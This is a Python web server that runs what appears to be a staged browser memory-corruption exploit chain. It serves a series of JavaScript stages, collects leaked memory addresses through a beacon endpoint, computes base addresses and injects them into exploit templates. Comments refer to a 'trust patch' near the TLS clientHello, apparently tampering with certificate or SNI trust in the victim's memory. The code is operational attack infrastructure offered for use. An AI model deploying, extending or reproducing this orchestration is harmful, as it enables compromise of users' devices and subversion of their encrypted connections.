#!/usr/bin/env python3
import http.server, os, time, urllib.parse, threading, re, datetime, sys

ROOT = os.environ.get('WEB_ROOT', os.path.dirname(os.path.abspath(__file__)))
HOST_IP = os.environ.get('HOST_IP', '')
TEMPLATES = os.path.join(ROOT, 'templates')
LOG = os.environ.get('BEACON_LOG', os.path.join(ROOT, 'beacons.log'))
SERVED = os.environ.get('SERVED_LOG', os.path.join(ROOT, 'served.log'))
STAMP = os.environ.get('SERVED_SID', os.path.join(ROOT, 'served_sid.txt'))
PORT = int(os.environ.get('PORT', '8080'))
LOCK = threading.Lock()

WAIT_HTML = b'<html><head><meta http-equiv="refresh" content="1;url=/reentry?go=1"></head><body>waiting for next stage<br><a href="/reentry">reload</a></body></html>'

KIND_PREFIX = {
    'scan': 'S286',
    'baseline': 'S287',
    'encdec': 'S288',
    'snitrust': 'S289',
    'cipher': 'S292',
    'mega': 'S293',
    'verify': 'S290',
}
TEMPLATE_FILE = {
    'scan': 'stage_scan.js',
    'baseline': 'stage_baseline.js',
    'encdec': 'stage_encdec.js',
    'snitrust': 'stage_snitrust.js',
    'cipher': 'stage_cipher.js',
    'mega': 'stage_mega.js',
    'verify': 'stage_verify.js',
}

MEGA_FLOW = bool(os.environ.get('MEGA_FLOW'))

if os.environ.get('SEQ_FLOW'):
    TEMPLATE_FILE['mega'] = 'stage_seq.js'

if os.environ.get('RELOC_BASELINE'):
    TEMPLATE_FILE['baseline'] = 'stage_baseline_reloc.js'

STATE = {
    'phase': 'idle',      # idle / active / done
    'runid': 0,
    'run_id': '',
    'kind': None,          # stage currently executing
    'pending': None,       # (html, sid, kind) ready to be served
    'pending_kind': None,
    'markers': {},
    'bases': None,
    'status_ok': False,
    'current_sid': '',
    'last_req': time.time(),
    'retries': {},
}

# Optional startup resume: RESUME_VERIFY=1 RESUME_RUNID=0205201 resumes at the
# (idempotent) final verify stage without restarting the earlier heavy stages.
if os.environ.get('RESUME_VERIFY'):
    STATE['phase'] = 'active'
    STATE['run_id'] = os.environ.get('RESUME_RUNID', 'resume')
    STATE['runid'] = 1
    STATE['kind'] = 'verify'
    STATE['pending'] = None
    STATE['pending_kind'] = None
    STATE['status_ok'] = False
    STATE['current_sid'] = 'R%sV' % STATE['run_id']
    STATE['last_req'] = time.time()


def logline(path, s):
    with open(path, 'a') as f:
        f.write(s + '\n'); f.flush()

def desc_off(base):
    return ((base >> 20) & 0xfff) * 4

def compute_bases(m):
    P2 = int(m['P2'], 16) - 0xbaf
    P5 = int(m['P5'], 16) - 0xbaf
    P6 = int(m['P6'], 16) - 0xbaf
    P8 = int(m['P8'], 16) - 0xbaf
    D1 = int(m['D1'], 16) - 0x300
    D6 = int(m['D6'], 16) - 0x100
    VSC = int(m['VSC'], 16)
    if VSC != 0:
        # VSC lives in the page immediately before clientHello; scan can also
        # find stale copies of the CH bytes, so trust VSC+0xbb when present.
        CH = VSC + 0xbb
    else:
        # VSC pattern disappears once the 0e 22 -> 0e 1f trust patch is applied.
        CH = int(m['CH'], 16) - 0x1c2
        VSC = CH - 0xbb
    # consistency checks
    if 'CH2' in m and (int(m['CH2'], 16) - 0xd8a) != CH:
        raise ValueError('CH/CH2 mismatch')
    P7 = int(m['P7'], 16) - 0x134
    SD = int(m['SD'], 16)
    if (P7 & 0xfff) != 0 or (CH & 0xfff) != 0:
        raise ValueError('misaligned P7/CH base')
    if not (0x40000000 <= P2 < 0x48000000 and 0x40000000 <= P6 < 0x48000000 and 0x40000000 <= CH < 0x48000000):
        raise ValueError('implausible scan base')
    return {'P2': P2, 'P5': P5, 'P6': P6, 'P8': P8, 'D1': D1, 'D6': D6, 'CH': CH, 'VSC': VSC, 'P7': P7, 'SD': SD}

def make_tokens(b):
    P2, P5, P6, P8, D1, D6, CH, VSC, P7, SD = (b[k] for k in ('P2','P5','P6','P8','D1','D6','CH','VSC','P7','SD'))
    t = {
        '@@P2@@': hex(P2), '@@P5@@': hex(P5), '@@P6@@': hex(P6), '@@P8@@': hex(P8),
        '@@D1@@': hex(D1), '@@D6@@': hex(D6), '@@CH@@': hex(CH), '@@VSC@@': hex(VSC),
        '@@P8_100@@': hex(P8 + 0x100), '@@P8_9CA@@': hex(P8 + 0x9ca),
        '@@D1_300@@': hex(D1 + 0x300), '@@D6_100@@': hex(D6 + 0x100), '@@D1_AA1@@': hex(D1 + 0xaa1),
        '@@D_P8@@': hex(desc_off(P8)), '@@D_P5@@': hex(desc_off(P5)),
        '@@D_D1@@': hex(desc_off(D1)), '@@D_D6@@': hex(desc_off(D6)),
        '@@D_P2@@': hex(desc_off(P2)), '@@D_P6@@': hex(desc_off(P6)), '@@D_CH@@': hex(desc_off(CH)),
        '@@D_VSC@@': hex(desc_off(VSC)),
        '@@ENC@@': hex(P6 + 0x537), '@@DEC@@': hex(P2 + 0x1ef),
        '@@P6_500@@': hex(P6 + 0x500), '@@P6_520@@': hex(P6 + 0x520), '@@P6_540@@': hex(P6 + 0x540),
        '@@P6_560@@': hex(P6 + 0x560), '@@P6_580@@': hex(P6 + 0x580),
        '@@P2_1E0@@': hex(P2 + 0x1e0), '@@P2_200@@': hex(P2 + 0x200), '@@P2_220@@': hex(P2 + 0x220),
        '@@P2_240@@': hex(P2 + 0x240), '@@P2_260@@': hex(P2 + 0x260),
        '@@CH_1C2@@': hex(CH + 0x1c2), '@@CH_1C3@@': hex(CH + 0x1c3),
        '@@CH_2EB@@': hex(CH + 0x2eb), '@@CH_2EC@@': hex(CH + 0x2ec),
        '@@CH_2E0@@': hex(CH + 0x2e0), '@@CH_300@@': hex(CH + 0x300),
        '@@CH_320@@': hex(CH + 0x320), '@@CH_340@@': hex(CH + 0x340),
        '@@CH_346@@': hex(CH + 0x346), '@@CH_347@@': hex(CH + 0x347),
        '@@VSC1@@': hex(VSC + 1), '@@VSC_LINE@@': hex(VSC & ~0x1f),
        '@@P7@@': hex(P7), '@@SD@@': hex(SD),
        '@@D_P7@@': hex(desc_off(P7)), '@@D_SD@@': hex(desc_off(SD)),
    }
    return t

def render_stage(kind, bases, run_id):
    fn = os.path.join(TEMPLATES, TEMPLATE_FILE[kind])
    js = open(fn, encoding='utf-8').read()
    # Templates are authored for the dev host 192.168.1.75; rewrite it to the
    # host IP this browser used to reach us (or HOST_IP env) for any LAN.
    host_ip = STATE.get('host_ip') or HOST_IP
    if host_ip:
        js = js.replace('192.168.1.75', host_ip)
    if bases is not None:
        toks = make_tokens(bases)
        # longest tokens first to avoid overlap (none share prefix usefully)
        for k in sorted(toks, key=len, reverse=True):
            js = js.replace(k, toks[k])
    letter = {'scan':'S','baseline':'A','encdec':'B','snitrust':'C','cipher':'D','mega':'M','verify':'V'}[kind]
    sid = 'R%s%s' % (run_id, letter)
    js = re.sub(r'var STAGE_ID="[^"]*";', 'var STAGE_ID="%s";' % sid, js, count=1)
    cleanup = "\n;try{if(typeof strings!=='undefined')strings=null;if(typeof safety!=='undefined')safety=null;if(typeof A!=='undefined')A=null;if(typeof B!=='undefined')B=null;if(typeof C!=='undefined')C=null;if(typeof D!=='undefined')D=null;if(typeof M!=='undefined')M=null;if(typeof leakLens!=='undefined')leakLens=null;if(typeof leakTmpls!=='undefined')leakTmpls=null;if(typeof spr!=='undefined')spr=null;if(typeof mapLens!=='undefined')mapLens=null;if(typeof mapTmpls!=='undefined')mapTmpls=null;if(typeof mapSpray!=='undefined')mapSpray=null;if(typeof bits!=='undefined')bits=null;if(typeof chars!=='undefined')chars=null;if(typeof code!=='undefined')code=null;if(typeof st!=='undefined')st=null;if(typeof arr!=='undefined')arr=null;if(typeof by!=='undefined')by=null;}catch(e){}\n"
    js_full = js + cleanup
    # One full top-level page per stage (fresh JS heap), direct meta-refresh to the
    # next stage. The last (verify) stage has no refresh. No iframe/eval/loader hops.
    if kind == 'verify':
        head = '<!doctype html><html><head><meta charset="utf-8"><title>reentry</title></head>'
    else:
        head = ('<!doctype html><html><head><meta charset="utf-8"><title>reentry</title>'
                '<meta http-equiv="refresh" content="2;url=/reentry?go=1"></head>')
    html = (head + '<body><pre id="out">reentry loading...</pre><script>\n'
            + js_full + '\n</script></body></html>')
    return html.encode('utf-8'), sid, js_full

def set_pending_locked(kind, bases=None):
    run_id = STATE['run_id']
    if kind != 'scan' and bases is None:
        bases = STATE['bases']
    html, sid, js = render_stage(kind, bases, run_id)
    STATE['pending'] = (html, sid, kind, js)
    STATE['pending_kind'] = kind

def start_run_locked():
    STATE['runid'] += 1
    STATE['run_id'] = '%s%d' % (time.strftime('%H%M%S'), STATE['runid'])
    STATE['phase'] = 'active'
    STATE['kind'] = 'scan'
    STATE['pending'] = None
    STATE['pending_kind'] = None
    STATE['markers'] = {}
    STATE['bases'] = None
    STATE['status_ok'] = False
    STATE['current_sid'] = ''
    STATE['retries'] = {}
    set_pending_locked('scan', None)

def parse_marker(e):
    m = re.match(r'^(S286)_(P2|P5|P6|P8|P7|D1|D6|CH|CH2|VSC|SD)\s+(0x[0-9a-fA-F]+)', e)
    if m:
        return m.group(2), m.group(3)[2:]
    return None

def handle_beacon_transition(e):
    with LOCK:
        if STATE['phase'] != 'active':
            return
        mm = parse_marker(e)
        if mm:
            STATE['markers'][mm[0]] = mm[1]
            return
        cur = STATE['kind']
        prefix = KIND_PREFIX.get(cur)
        if prefix:
            sm = re.match(r'^' + prefix + r'_STATUS\b.*\bst=([0-9a-fA-F]{8})', e)
            if sm:
                STATE['status_ok'] = (sm.group(1).lower() == '600d0001')
                return
        if e.startswith('S286_REOPEN') and cur == 'scan':
            try:
                need = ['P2','P5','P6','P8','P7','D1','D6','CH','VSC','SD']
                if all(k in STATE['markers'] for k in need):
                    STATE['bases'] = compute_bases(STATE['markers'])
                    nk = 'mega' if MEGA_FLOW else 'baseline'
                    STATE['kind'] = nk
                    STATE['status_ok'] = False
                    set_pending_locked(nk)
                else:
                    STATE['phase'] = 'done'
            except Exception as ex:
                logline(LOG, 'PIPELINE_ERR scan bases: ' + repr(ex))
                STATE['phase'] = 'done'
            return
        if e.startswith('S293_REOPEN') and cur == 'mega':
            if STATE['status_ok']:
                STATE['kind'] = 'verify'; STATE['status_ok'] = False; set_pending_locked('verify')
            else:
                STATE['phase'] = 'done'
            return
        if e.startswith('S287_REOPEN') and cur == 'baseline':
            if STATE['status_ok']:
                STATE['kind'] = 'encdec'; STATE['status_ok'] = False; set_pending_locked('encdec')
            else:
                STATE['phase'] = 'done'
            return
        if e.startswith('S288_REOPEN') and cur == 'encdec':
            if STATE['status_ok']:
                STATE['kind'] = 'snitrust'; STATE['status_ok'] = False; set_pending_locked('snitrust')
            else:
                STATE['phase'] = 'done'
            return
        if e.startswith('S289_REOPEN') and cur == 'snitrust':
            if STATE['status_ok']:
                STATE['kind'] = 'cipher'; STATE['status_ok'] = False; set_pending_locked('cipher')
            else:
                STATE['phase'] = 'done'
            return
        if e.startswith('S292_REOPEN') and cur == 'cipher':
            if STATE['status_ok']:
                STATE['kind'] = 'verify'; STATE['status_ok'] = False; set_pending_locked('verify')
            else:
                STATE['phase'] = 'done'
            return
        if e.startswith('S290_DONE') and cur == 'verify':
            STATE['phase'] = 'done'
            STATE['kind'] = None
            return

class H(http.server.BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.0'
    def log_message(self, *a):
        pass
    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(u.query)
        try:
            h = (self.headers.get('Host') or '').split(':')[0].strip()
            if h and h not in ('localhost', '127.0.0.1', '::1'):
                STATE['host_ip'] = h
        except Exception:
            pass
        if u.path == '/b':
            e = qs.get('e', [''])[0]
            t = qs.get('t', [''])[0]
            logline(LOG, time.strftime('%H:%M:%S') + ' /b?e=' + urllib.parse.quote(e, safe='') + '&t=' + t)
            try:
                handle_beacon_transition(e)
            except Exception as ex:
                logline(LOG, 'PIPELINE_EXC ' + repr(ex))
            body = b'OK'
            self.send_response(200); self.send_header('Content-Type', 'text/plain')
            self.send_header('Content-Length', str(len(body))); self.send_header('Cache-Control', 'no-store')
            self.end_headers(); self.wfile.write(body); return
        if u.path.endswith('.html') and '/' not in u.path.strip('/'):
            name = u.path.strip('/')
            if name != 'reentry.html':
                try:
                    body = open(os.path.join(ROOT, name), 'rb').read()
                    self.send_response(200); self.send_header('Content-Type', 'text/html; charset=utf-8')
                    self.send_header('Content-Length', str(len(body))); self.send_header('Cache-Control', 'no-store')
                    self.end_headers(); self.wfile.write(body)
                    logline(SERVED, time.strftime('%Y-%m-%d %H:%M:%S') + ' ' + self.client_address[0] + ' ' + self.path + ' static')
                except Exception:
                    self.send_response(404); self.end_headers()
                return
        if u.path == '/stage.js':
            now = time.time()
            js_out = b''
            sid = ''
            with LOCK:
                STATE['last_req'] = now
                if STATE['phase'] == 'active' and STATE['pending'] is None and STATE['kind'] in ('scan','baseline','encdec','snitrust','cipher','mega','verify'):
                    k = STATE['kind']
                    n = STATE.get('retries', {}).get(k, 0)
                    if n < 20:
                        STATE.setdefault('retries', {})[k] = n + 1
                        STATE['status_ok'] = False
                        set_pending_locked(k)
                        logline(LOG, 'RETRY_STAGE ' + k + ' #' + str(n + 1))
                    else:
                        STATE['phase'] = 'done'; STATE['kind'] = None
                        logline(LOG, 'RETRY_EXHAUSTED ' + k)
                if STATE['phase'] == 'active' and STATE['pending'] is not None:
                    html, sid, kind, js = STATE['pending']
                    STATE['pending'] = None
                    STATE['current_sid'] = sid
                    STATE['kind'] = kind
                    STATE['status_ok'] = False
                    js_out = js.encode('utf-8')
                    try: open(STAMP, 'w').write(sid)
                    except Exception: pass
            self.send_response(200); self.send_header('Content-Type', 'application/javascript; charset=utf-8')
            self.send_header('Content-Length', str(len(js_out)))
            self.send_header('Cache-Control', 'no-store, no-cache, must-revalidate')
            self.end_headers(); self.wfile.write(js_out)
            logline(SERVED, time.strftime('%Y-%m-%d %H:%M:%S') + ' ' + self.client_address[0] + ' ' + self.path + (' stage sid=' + sid if js_out else ' empty'))
            return
        if u.path == '/wait':
            now = time.time()
            with LOCK:
                STATE['last_req'] = now
                # If the just-finished stage did not advance (no STATUS/REOPEN),
                # re-serve the same stage automatically (e.g. leak retry).
                if STATE['phase'] == 'active' and STATE['pending'] is None and STATE['kind'] in ('scan','baseline','encdec','snitrust','cipher','mega','verify'):
                    k = STATE['kind']
                    n = STATE.get('retries', {}).get(k, 0)
                    if n < 20:
                        STATE.setdefault('retries', {})[k] = n + 1
                        STATE['status_ok'] = False
                        set_pending_locked(k)
                        logline(LOG, 'RETRY_STAGE ' + k + ' #' + str(n + 1))
                    else:
                        STATE['phase'] = 'done'; STATE['kind'] = None
                        logline(LOG, 'RETRY_EXHAUSTED ' + k)
                body = WAIT_HTML; sid = STATE['current_sid']
            self.send_response(200); self.send_header('Content-Type', 'text/html; charset=utf-8')
            self.send_header('Content-Length', str(len(body)))
            self.send_header('Cache-Control', 'no-store, no-cache, must-revalidate')
            self.end_headers(); self.wfile.write(body)
            logline(SERVED, time.strftime('%Y-%m-%d %H:%M:%S') + ' ' + self.client_address[0] + ' ' + self.path + ' wait sid=' + sid + ' last=' + sid)
            return
        if u.path in ('/reentry', '/', '/reentry.html'):
            now = time.time()
            with LOCK:
                bare = (u.path in ('/reentry', '/', '/reentry.html') and not qs)
                forced = ('force' in qs) or ('start' in qs) or ('r' in qs)
                have_go = ('go' in qs)
                started = False
                if forced or STATE['phase'] == 'idle' or (STATE['phase'] == 'done' and now - STATE['last_req'] > 10.0):
                    start_run_locked(); started = True
                STATE['last_req'] = now
                if have_go and STATE['phase'] == 'active' and STATE['pending'] is None and STATE['kind'] in ('scan','baseline','encdec','snitrust','cipher','mega','verify'):
                    k = STATE['kind']
                    n = STATE.get('retries', {}).get(k, 0)
                    if n < 20:
                        STATE.setdefault('retries', {})[k] = n + 1
                        STATE['status_ok'] = False
                        set_pending_locked(k)
                        logline(LOG, 'RETRY_STAGE ' + k + ' #' + str(n + 1))
                    else:
                        STATE['phase'] = 'done'; STATE['kind'] = None
                        logline(LOG, 'RETRY_EXHAUSTED ' + k)
                if STATE['pending'] is not None and (started or have_go):
                    html, sid, kind, js = STATE['pending']
                    STATE['pending'] = None
                    STATE['current_sid'] = sid
                    STATE['kind'] = kind
                    STATE['status_ok'] = False
                    body = html; kind_s = 'stage'
                    try: open(STAMP, 'w').write(sid)
                    except Exception: pass
                else:
                    body = WAIT_HTML; kind_s = 'wait'
                    sid = STATE['current_sid']
                last = STATE['current_sid']
            self.send_response(200); self.send_header('Content-Type', 'text/html; charset=utf-8')
            self.send_header('Content-Length', str(len(body)))
            self.send_header('Cache-Control', 'no-store, no-cache, must-revalidate')
            self.end_headers(); self.wfile.write(body)
            logline(SERVED, time.strftime('%Y-%m-%d %H:%M:%S') + ' ' + self.client_address[0] + ' ' + self.path + ' ' + kind_s + ' sid=' + sid + ' last=' + last)
            return
        body = b'not found'
        self.send_response(404); self.send_header('Content-Length', str(len(body))); self.end_headers(); self.wfile.write(body)

http.server.ThreadingHTTPServer.allow_reuse_address = True
srv = http.server.ThreadingHTTPServer(('0.0.0.0', PORT), H)
print('dyn_server v2 listening %d root=%s' % (PORT, ROOT), flush=True)
srv.serve_forever()
